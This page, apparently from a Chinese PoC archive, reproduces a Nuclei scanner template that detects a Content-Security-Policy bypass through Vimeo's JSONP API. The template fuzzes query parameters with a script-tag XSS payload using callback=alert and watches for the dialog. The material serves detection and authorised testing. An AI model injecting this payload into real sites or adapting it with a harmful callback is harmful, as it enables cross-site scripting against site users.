---
title: 'vimeo-csp-bypass: Content-Security-Policy Bypass - Vimeo'
cve: ''
severity: 中危
type: ''
vendor: ''
product: vimeo
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/vimeo-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/1LyfaqNkImUXag4EGJogwS1UtFN-PpdTT5cAvNYX2bE4RCSSl1dD_Bha83hRmWuDUS6xe40W1MiPoIxGCrYB88VR3FmyzZxucyZm
references:
- https://stackoverflow.com/questions/13826725/how-do-i-show-video-content-when-content-security-policy-is-in-place
- https://canvas.nu/language/sv/vimeo-video-and-content-security-policy-problems-video-not-showing
- https://csplite.com/csp/test52/
- https://lampiaosec.github.io/articles/vimeo-privacy-bypass/
- https://github.com/vimeo/player.js/issues/1032
- https://vimeo.com/1003690972
- https://www.vidbeo.com/support/developers/how-do-i-allow-embedding-videos-in-our-content-security-policy-csp/
---

# vimeo-csp-bypass: Content-Security-Policy Bypass - Vimeo

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1LyfaqNkImUXag4EGJogwS1UtFN-PpdTT5cAvNYX2bE4RCSSl1dD_Bha83hRmWuDUS6xe40W1MiPoIxGCrYB88VR3FmyzZxucyZm) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：vimeo
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: vimeo-csp-bypass

info:
  name: Content-Security-Policy Bypass - Vimeo
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,vimeo,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "vimeo.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: vimeo_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://vimeo.com/api/v2/video/1006042481.json?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "vimeo_csp_xss == true"
# digest: 4a0a00473045022100c0144e6d68a3a0cda8e58efef0345767984b3c5197ebd8e4559eba6e4bd179aa02200bd3fdb9c160c89dabdea50fdb6dde615b4195917f0f81bc07facfd90ac509ad:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vimeo-csp-bypass-content-security-policy-bypass-vimeo.yaml`](../../pocs/2025/2025_vimeo-csp-bypass-content-security-policy-bypass-vimeo.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/vimeo-csp-bypass.yaml
- https://stackoverflow.com/questions/13826725/how-do-i-show-video-content-when-content-security-policy-is-in-place
- https://canvas.nu/language/sv/vimeo-video-and-content-security-policy-problems-video-not-showing
- https://csplite.com/csp/test52/
- https://lampiaosec.github.io/articles/vimeo-privacy-bypass/
- https://github.com/vimeo/player.js/issues/1032
- https://vimeo.com/1003690972
- https://www.vidbeo.com/support/developers/how-do-i-allow-embedding-videos-in-our-content-security-policy-csp/
